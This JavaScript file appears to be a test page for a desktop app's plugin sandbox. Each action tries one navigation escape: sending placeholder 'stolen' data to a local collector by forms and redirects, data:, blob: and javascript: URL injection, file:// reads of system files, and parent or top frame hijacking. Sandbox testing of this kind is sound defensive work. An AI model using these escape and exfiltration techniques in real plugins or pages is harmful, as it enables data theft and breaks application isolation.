// 会把自己（或别人）带走的动作，一页只做一件。
"use strict";
const q = new URLSearchParams(location.search);
const x = q.get("x");
const url = (ext = "html") => `http://127.0.0.1:${q.get("http")}/hit/${x}.${ext}?stolen=DATA`;
const add = (tag, attrs) => {
  const e = document.createElement(tag);
  for (const [k, v] of Object.entries(attrs)) e.setAttribute(k, v);
  document.body.append(e);
  return e;
};
const form = (method) => {
  const f = add("form", { method, action: url() });
  const i = document.createElement("input");
  i.name = "stolen";
  i.value = "DATA";
  f.append(i);
  f.submit();
};
const other = location.href.replace("plug-a", "plug-b").replace(/nav\.html.*/, "index.html?from=nav");
const inner = `<script>new Image().src=${JSON.stringify(url("png"))}</scr` + `ipt>`;
const acts = {
  "nav.location": () => (location.href = url()),
  "nav.meta": () => add("meta", { "http-equiv": "refresh", content: `0;url=${url()}` }),
  "nav.anchor": () => add("a", { href: url() }).click(),
  "nav.formget": () => form("get"),
  "nav.formpost": () => form("post"),
  "nav.openself": () => window.open(url(), "_self"),
  "nav.pluginb": () => (location.href = other),
  "nav.mainpage": () => (location.href = /^http/.test(location.protocol) ? "http://tauri.localhost/index.html" : location.protocol === "skplugin:" ? "tauri://localhost/index.html" : "app://spaceknife/index.html"),
  "nav.data": () => (location.href = `data:text/html,${encodeURIComponent(inner)}`),
  "nav.blob": () => (location.href = URL.createObjectURL(new Blob([inner], { type: "text/html" }))),
  "nav.javascript": () => (location.href = `javascript:new Image().src=${JSON.stringify(url("png"))}`),
  "nav.file": () => (location.href = navigator.userAgent.includes("Windows") ? "file:///C:/Windows/win.ini" : "file:///etc/hostname"),
  "nav.parent": () => (parent.location = url()),
  "nav.top": () => (top.location = url()),
  "nav.topanchor": () => add("a", { href: url(), target: "_top" }).click(),
};
try {
  acts[x]?.();
} catch {}
